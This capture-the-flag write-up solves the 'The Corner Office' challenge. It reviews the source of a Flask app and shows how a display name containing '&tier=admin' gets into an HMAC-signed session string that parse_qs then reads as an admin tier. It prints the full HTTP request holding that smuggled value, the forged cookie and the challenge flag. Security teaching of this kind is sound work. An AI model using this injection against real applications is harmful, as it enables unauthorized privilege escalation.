# Challenge 3: The Corner Office

![Date](https://img.shields.io/badge/Date-26.12.2026-brightgreen.svg)  
![Value](https://img.shields.io/badge/Value-200-blue.svg) 

## Description 

Our lead from the previous challenge [Forge Me an Invite](https://github.com/BaadMaro/CTF/blob/main/PwnArena%20Operation%20Wrecking%20Ball/Forge%20Me%20an%20Invite/README.md)

- The App http://162.243.72.135:50505/ and source code [git.zip](https://github.com/BaadMaro/CTF/blob/main/PwnArena%20Operation%20Wrecking%20Ball/The%20Corner%20Office/git.zip)

## Detailed solution 

The last part of the previous challenge gave us a valid session with the affiliate role

<img width="2559" height="1528" alt="image" src="https://github.com/user-attachments/assets/c7b62852-5d10-4b41-b216-3e927d862f5e" />

Now let's track the display name change feature in the dashboard 

It's a POST request to `/profile` using the `display_name` parameter. After making the request we get redirect to `/dashboard` again with new session cookie

```py
@app.post("/profile")
def profile():
    sess = current()
    if not sess:
        abort(401)
    name = request.form.get("display_name", "")
    con = db()
    con.execute("UPDATE users SET name=? WHERE uid=?", (name, sess["uid"]))
    con.commit()
    con.close()
    # refresh the session so the UI reflects the new display name
    resp = make_response(redirect("/dashboard"))
    resp.set_cookie("gm_session", signing.issue(sess["uid"], name, sess["tier"]))
    return resp
```

The `/dashboard` route renders the page using the template `dashboard.html`

```py
@app.get("/dashboard")
def dashboard():
    sess = current()
    if not sess:
        return redirect("/")
    flags = _flags()
    return render_template("dashboard.html", sess=sess,
                           convs=visible_threads(sess), active_tid=None,
                           is_admin=rank(sess["tier"]) >= TIER_RANK["admin"],
                           flag_foothold=flags["L1"], flag_admin=flags["L2"])
```

Our injection `sess.name`, aka display_name, is safe against SSTI because the engine evaluates `sess.name` as a variable expression 

```html
{% extends "base.html" %}
{% block title %}dashboard · GhostTalk{% endblock %}
{% block body %}
<div class="main-head">
  <div><h3>Welcome back, {{ sess.name }}</h3>
  <p class="sub">tier {{ sess.tier }} · pick a channel on the left</p></div>
</div>
<div class="pane-scroll">
  <div class="sys">
    <p>Affiliate access confirmed.</p>
    <p class="flag">{{ flag_foothold }}</p>
  </div>
  {% if is_admin %}
  <div class="sys admin">
    <p>Administrative session. The <a href="/builds">builds channel</a> is now in your channel list.</p>
    <p class="flag">{{ flag_admin }}</p>
  </div>
  {% endif %}
  <div class="profile">
    <h4>Display name</h4>
    <p class="muted">Shown to other operators and carried in your session.</p>
    <form method="post" action="/profile" class="inline-form">
      <input type="text" name="display_name" value="{{ sess.name }}">
      <button class="btn" type="submit">Save</button>
    </form>
  </div>
</div>
{% endblock %}
```

So we need to check the second part after changing the name which is `signing.issue`

```py
    # refresh the session so the UI reflects the new display name
    resp = make_response(redirect("/dashboard"))
    resp.set_cookie("gm_session", signing.issue(sess["uid"], name, sess["tier"]))
```

The function is imported from the `signing.py` file

```py
"""Session token signing for GhostTalk.

Sessions are a signed, URL-safe token: b64(canonical) + "." + HMAC-SHA256(canonical).
The MAC is verified in constant time on every request, so a client cannot tamper
with a token without knowing the server secret.
"""
import os
import hmac
import hashlib
import base64
from urllib.parse import parse_qs


def _secret() -> bytes:
    return os.environ.get("SESSION_SECRET", "change-me-in-prod").encode()


def issue(uid, name, tier) -> str:
    # canonical attributes for the session, then sign
    canon = f"uid={uid}&name={name}&tier={tier}"
    mac = hmac.new(_secret(), canon.encode(), hashlib.sha256).hexdigest()
    raw = base64.urlsafe_b64encode(canon.encode()).decode()
    return f"{raw}.{mac}"


def read(cookie: str):
    try:
        raw, mac = cookie.rsplit(".", 1)
        canon = base64.urlsafe_b64decode(raw.encode()).decode()
    except Exception:
        return None
    expected = hmac.new(_secret(), canon.encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(expected, mac):
        return None
    f = parse_qs(canon)
    return {
        "uid": f.get("uid", [""])[0],
        "name": f.get("name", [""])[0],
        "tier": f.get("tier", [""])[0],
    }

```

After changing our name using POST `/profile` the function call is `signing.issue(sess["uid"], name, sess["tier"])` and the `name` is our controlled input (display_name => SQL update name)

name is used directly without escaping in f-string `canon = f"uid={uid}&name={name}&tier={tier}"` 

We can inject our tier value with name like `username&tier=admin` which will be `uid=X&name=x&tier=admin&tier=affiliate` in `canon` value

Now in the read function, the tier value that will be used is the first one `"tier", [""])[0]` which is `admin` via our injection

```py
    f = parse_qs(canon)
    return {
        "uid": f.get("uid", [""])[0],
        "name": f.get("name", [""])[0],
        "tier": f.get("tier", [""])[0],
    }
```

Now let's change name with injected tier=admin


```http
POST /profile HTTP/1.1
Host: 162.243.72.135:50505
Content-Length: 36
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Origin: http://162.243.72.135:50505
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://162.243.72.135:50505/dashboard
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: gm_session=dWlkPTExOCZuYW1lPWFhYS5hYWFhYSZ0aWVyPWFmZmlsaWF0ZQ==.ed6f8603b8a4122ebe4690859bfd9bd135976cc67e33bbd80b2e4c82ce672e6a
Connection: keep-alive

display_name=baadmaro%26tier%3Dadmin
```

```http
HTTP/1.1 302 FOUND
Server: nginx/1.26.3
Date: Sat, 26 Dec 2026 07:02:10 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 207
Connection: keep-alive
Location: /dashboard
Set-Cookie: gm_session=dWlkPTExOCZuYW1lPWJhYWRtYXJvJnRpZXI9YWRtaW4mdGllcj1hZmZpbGlhdGU=.8236968a113273cb9868c94b647fb3b56a6a2ea4a9d8c10801ff6e54291d686e; Path=/

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/dashboard">/dashboard</a>. If not, click the link.

```

Confirmed injection in first part of the cookie `uid=118&name=baadmaro&tier=admin&tier=affiliate`

We got redirected to `/dashboard` with confirmed admin access 

<img width="2559" height="1527" alt="image" src="https://github.com/user-attachments/assets/1af998b4-f50e-4a09-865e-db285ed8081b" />

## Flag 

```
pwn{6aaccf1becebdae6ed467748b7e654e8}
```

## Lead for next challenge

New endpoint available after gaining admin access http://162.243.72.135:50505/builds 

<img width="2559" height="1527" alt="image" src="https://github.com/user-attachments/assets/8c107c71-66c9-4d8f-929f-c165f9fb7c56" />

